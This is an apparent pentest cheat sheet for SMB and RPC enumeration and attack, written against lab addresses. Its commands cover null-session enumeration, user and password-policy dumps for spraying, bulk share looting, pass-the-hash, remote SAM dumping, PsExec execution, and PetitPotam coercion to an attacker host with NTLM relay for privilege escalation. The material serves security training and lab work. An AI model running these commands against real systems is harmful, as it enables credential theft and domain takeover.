---
title: "SMB and RPC Cheat Sheet: Shares, Permissions and Remote Access"
description: "SMB shares, guest access, file permissions, RPC enumeration, remote execution and signing checks."
icon: network-wired
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  tags:
    visible: false
---
# SMB & RPC

<p><i class="fa-network-wired" style="color:violet;">:network-wired:</i> <strong>135 / 139 / 445 TCP</strong></p>

**Port details:** 445/TCP SMB; 139/TCP legacy transport; 135/TCP RPC endpoint mapper plus dynamic RPC ports

## Quick start

{% code title="Identify SMB dialects and signing policy" overflow="wrap" %}
```bash
TARGET=192.0.2.10
DOMAIN=LAB
USER=analyst
SHARE=Reports
read -rsp 'Password: ' PASS; printf '\n'

nmap -sV -p 139,445 --script smb-protocols,smb2-security-mode "$TARGET"
```
{% endcode %}


Examples below also include Windows tools, client-console instructions and optional alternatives. Replace illustrative addresses, domains and credentials before use. Blocks labeled **Reference template** need completion; they are not ready-to-run shell commands.

<details open>

<summary>Anonymous, guest and authenticated shares</summary>

Empty identity, guest and guest mapping differ. Session success does not prove file access. Retrieve selected files; inspect SYSVOL and backups for scripts, configuration and credentials. GPP cpassword requires decoding.

{% code title="Test an explicitly empty identity and list shares" overflow="wrap" %}
```bash
smbclient -L "$TARGET" -U '%' -N
```
{% endcode %}

{% code title="Test the guest account separately" overflow="wrap" %}
```bash
smbclient -L "$TARGET" -U 'guest%' -N
```
{% endcode %}

{% code title="Enumerate share access with a known domain account" overflow="wrap" %}
```bash
nxc smb "$TARGET" -d "$DOMAIN" -u "$USER" -p "$PASS" --shares
```
{% endcode %}

{% code title="Browse and retrieve a selected file; password is prompted" overflow="wrap" %}
```bash
smbclient "//$TARGET/$SHARE" -U "$DOMAIN/$USER" -c 'ls; get report.txt'
```
{% endcode %}

{% code title="Suppress password prompting and inspect the resulting session" overflow="wrap" %}
```bash
smbclient -L //10.10.10.10 -N
```
{% endcode %}

{% code title="Try the guest account with an empty password" overflow="wrap" %}
```bash
smbclient -L //10.10.10.10 -U 'guest%'
```
{% endcode %}

{% code title="Test an empty identity and inspect the resulting access" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u '' -p ''
```
{% endcode %}

{% code title="Guest fallback test — many hosts map unknown users to guest on empty creds" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u 'a' -p ''
```
{% endcode %}

{% code title="Open an anonymous RPC session for srvinfo / enumdomusers queries" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10
```
{% endcode %}

{% code title="Enumerate shares plus READ/WRITE permissions over a null session" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u '' -p '' --shares
```
{% endcode %}

{% code title="Full anonymous sweep: OS, users, groups, shares, password policy, RID cycling" overflow="wrap" %}
```text
enum4linux-ng -A -u '' -p '' 10.10.10.10
```
{% endcode %}

{% code title="smbmap null session — quick share list with access flags (READ/WRITE/NO ACCESS)" overflow="wrap" %}
```text
smbmap -H 10.10.10.10 -u null -p ''
```
{% endcode %}

{% code title="Replaces the deprecated perl enum4linux; -A = all simple checks" overflow="wrap" %}
```text
enum4linux-ng -A -u user -p 'Password1' 10.10.10.10
```
{% endcode %}

{% code title="List shares with effective permissions for the authenticated user" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --shares
```
{% endcode %}

{% code title="Dump domain users via SAMR (incl. badpwdcount — useful before spraying)" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --users
```
{% endcode %}

{% code title="Enumerate domain groups and membership" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --groups
```
{% endcode %}

{% code title="Pull password policy (lockout threshold, min length) to tune spraying" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --pass-pol
```
{% endcode %}

{% code title="Show users with active sessions — map admins to boxes for lateral movement" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --loggedon-users
```
{% endcode %}

{% code title="Reference template: Pass-the-Hash authentication (NTLM hash instead of cleartext password)" overflow="wrap" %}
```text
nxc smb 10.10.10.10 -u user -H <NThash> --shares
```
{% endcode %}

{% code title="Recursive share walk to depth 5 with permissions — fast WRITE-target hunting" overflow="wrap" %}
```text
smbmap -H 10.10.10.10 -u user -p 'Password1' -R --depth 5
```
{% endcode %}

{% code title="Interactive shell on a share — ls, cd, get, mget, prompt off, recurse on" overflow="wrap" %}
```bash
smbclient //10.10.10.10/Share -U 'user%Password1'
```
{% endcode %}

{% code title="Recursively list every file in a share non-interactively" overflow="wrap" %}
```bash
smbclient //10.10.10.10/Share -N -c 'recurse ON; ls'
```
{% endcode %}

{% code title="Bulk-download an entire share without per-file prompts" overflow="wrap" %}
```bash
smbclient //10.10.10.10/Share -N -c 'prompt OFF; recurse ON; mget *'
```
{% endcode %}

{% code title="Output lands in /tmp/nxc_hosted/ — grep it for configs, .kdbx, scripts" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' -M spider_plus
```
{% endcode %}

{% code title="Spider and auto-download matching files (filter via EXCLUDE_DIR / pattern opts)" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' -M spider_plus -o DOWNLOAD_FLAG=True
```
{% endcode %}

{% code title="Search shares and download files matching a regex (configs, secrets)" overflow="wrap" %}
```text
smbmap -H 10.10.10.10 -u user -p 'Password1' -A '\.(conf|ini|xml|txt)$'
```
{% endcode %}

{% code title="Grab a specific file off a share by path" overflow="wrap" %}
```text
smbmap -H 10.10.10.10 -u user -p 'Password1' --download 'Share\flag.txt'
```
{% endcode %}

{% code title="Mount the share locally so you can grep/find across it with native tools" overflow="wrap" %}
```text
mount -t cifs //10.10.10.10/Share /mnt/smb -o username=user,password=Password1
```
{% endcode %}

</details>

<details open>

<summary>RPC users, groups and password policy</summary>

RID cycling resolves numeric identities, not passwords. rpcclient commonly uses SMB named pipes, so not every RPC query requires TCP/135.

{% code title="Query domain information with rpcclient" overflow="wrap" %}
```bash
rpcclient -U "$DOMAIN/$USER" "$TARGET" -c 'enumdomusers; enumdomgroups; getdompwinfo'
```
{% endcode %}

{% code title="Enumerate users and resolve RIDs where permitted" overflow="wrap" %}
```bash
nxc smb "$TARGET" -d "$DOMAIN" -u "$USER" -p "$PASS" --users
nxc smb "$TARGET" -d "$DOMAIN" -u "$USER" -p "$PASS" --rid-brute
```
{% endcode %}

{% code title="Enumerate domain users over RPC when SAMR is anonymously accessible" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10 -c 'enumdomusers'
```
{% endcode %}

{% code title="List domain groups (note the RIDs to expand membership next)" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10 -c 'enumdomgroups'
```
{% endcode %}

{% code title="List members (RIDs) of a group — 0x200 (512) is Domain Admins" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10 -c 'querygroupmem 0x200'
```
{% endcode %}

{% code title="Detail a user by RID — 0x1f4 (500) is the built-in Administrator" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10 -c 'queryuser 0x1f4'
```
{% endcode %}

{% code title="Works through guest/null even when SAMR enumeration is restricted" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u guest -p '' --rid-brute 10000
```
{% endcode %}

{% code title="impacket RID cycling via SID-to-name lookups (LSAT) over a null/guest session" overflow="wrap" %}
```text
lookupsid.py guest@10.10.10.10 -no-pass
```
{% endcode %}

{% code title="Retrieve the domain SID — prefix for hand-crafting RID lookups" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10 -c 'lsaquery'
```
{% endcode %}

{% code title="Read minimum password length and complexity policy over RPC" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10 -c 'getdompwinfo'
```
{% endcode %}

</details>

<details open>

<summary>Remote execution and vulnerability prerequisites</summary>

PsExec creates a service and needs administrative-share plus Service Control Manager access. For local NetExec credentials use --local-auth where applicable. SMBv1 alone does not prove MS17-010. Missing mandatory signing is only one relay prerequisite; a usable authentication source and privileged target path are also needed.

{% code title="Use an NT hash for SMB access" overflow="wrap" %}
```bash
nxc smb "$TARGET" -d "$DOMAIN" -u "$USER" -H 'NT_HASH' --shares
```
{% endcode %}

{% code title="Execute through a temporary service when administrative access permits it" overflow="wrap" %}
```bash
impacket-psexec "$DOMAIN/$USER@$TARGET" whoami
```
{% endcode %}

{% code title="Check MS17-010 on a relevant legacy Windows host" overflow="wrap" %}
```bash
nmap -p 445 --script smb-vuln-ms17-010 "$TARGET"
```
{% endcode %}

{% code title="Check for EternalBlue (MS17-010) on SMBv1 hosts" overflow="wrap" %}
```bash
nmap -p445 --script smb-vuln-ms17-010 10.10.10.10
```
{% endcode %}

{% code title="Test a DC for Zerologon (CVE-2020-1472) — non-destructive check" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' -M zerologon
```
{% endcode %}

{% code title="Probe PetitPotam / PrinterBug / DFSCoerce coercion vectors across hosts" overflow="wrap" %}
```bash
nxc smb 10.10.10.0/24 -u user -p 'Password1' -M coerce_plus
```
{% endcode %}

{% code title="Reference template: Coerce a DC into authenticating to your host (MS-EFSRPC) for relay" overflow="wrap" %}
```text
PetitPotam.py -u user -p 'Password1' -d domain.com <attacker_ip> <DC_ip>
```
{% endcode %}

{% code title="Relay coerced/captured NTLM auth to signing-disabled SMB targets" overflow="wrap" %}
```text
ntlmrelayx.py -tf relay_targets.txt -smb2support
```
{% endcode %}

{% code title="Reference template: Relay machine auth to LDAP for RBCD-based privilege escalation" overflow="wrap" %}
```text
ntlmrelayx.py -t ldap://<DC_ip> --delegate-access -smb2support
```
{% endcode %}

{% code title="Remotely dump the local SAM database (requires local admin)" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --sam
```
{% endcode %}

{% code title="List only shares you can read or write — fast triage on large estates" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --shares --filter-shares READ WRITE
```
{% endcode %}

</details>

<details open>

<summary>Discovery and protocol compatibility</summary>

Use NetExec for current SMB workflows. CrackMapExec examples are legacy alternatives; check installed options. Allowing NT1 as a minimum does not force SMBv1. Authenticate separately from protocol and signing checks.

{% code title="Find live SMB hosts across a subnet (NetBIOS 139, direct-host 445)" overflow="wrap" %}
```bash
nmap -p 139,445 --open -oG smb.gnmap 10.10.10.0/24
```
{% endcode %}

{% code title="Inspect supported SMB dialects" overflow="wrap" %}
```bash
nmap -p445 --script smb-protocols 10.10.10.10
```
{% endcode %}

{% code title="Reveals NetBIOS name and domain without auth" overflow="wrap" %}
```bash
nmap -p445 --script smb-os-discovery 10.10.10.10
```
{% endcode %}

{% code title="Inspect signing requirements before relay analysis" overflow="wrap" %}
```bash
nmap -p445 --script smb-security-mode,smb2-security-mode 10.10.10.10
```
{% endcode %}

{% code title="One line gives you the whole subnet&#x27;s SMB posture" overflow="wrap" %}
```bash
nxc smb 10.10.10.0/24
```
{% endcode %}

{% code title="Build a list of hosts where SMB signing is disabled (relay-ready)" overflow="wrap" %}
```bash
crackmapexec smb 10.10.10.10 --gen-relay-list relay_targets.txt
```
{% endcode %}

{% code title="NetBIOS name scan — hostnames, MAC, and logged-on user where exposed" overflow="wrap" %}
```text
nbtscan -r 10.10.10.0/24
```
{% endcode %}

{% code title="Allow legacy SMB negotiation only when required" overflow="wrap" %}
```bash
smbclient -L //10.10.10.10 -N --option='client min protocol=NT1'
```
{% endcode %}

</details>

## Troubleshooting

| Symptom | Check next |
| --- | --- |
| STATUS_LOGON_FAILURE | Check domain versus local authentication, password handling and account state. |
| STATUS_ACCESS_DENIED | Distinguish valid authentication from missing share, file, RPC or administrative permissions. |
| Server rejects legacy dialects | Use supported dialects; do not force SMBv1 across the whole assessment. |

## References and next steps

- [Samba smbclient](https://www.samba.org/samba/docs/current/man-html/smbclient.1.html)
- [NetExec share permissions](https://www.netexec.wiki/smb-protocol/enumeration/enumerate-shares-and-access)
- [Impacket PsExec](https://github.com/fortra/impacket/blob/master/examples/psexec.py)
- [Nmap signing policy](https://nmap.org/nsedoc/scripts/smb2-security-mode.html)
- [Nmap MS17-010 check](https://nmap.org/nsedoc/scripts/smb-vuln-ms17-010.html)
- [User descriptions and shares: Cicada](../hackthebox/windows-easy/cicada-hackthebox-writeup.md)
- [SYSVOL and Kerberoasting: Active](../hackthebox/windows-easy/active-hackthebox-writeup.md)
- [AD lateral movement](../active-directory/lateral-movement/README.md)
- [File transfer methods](../cheat-sheets/post-exploitation.md)
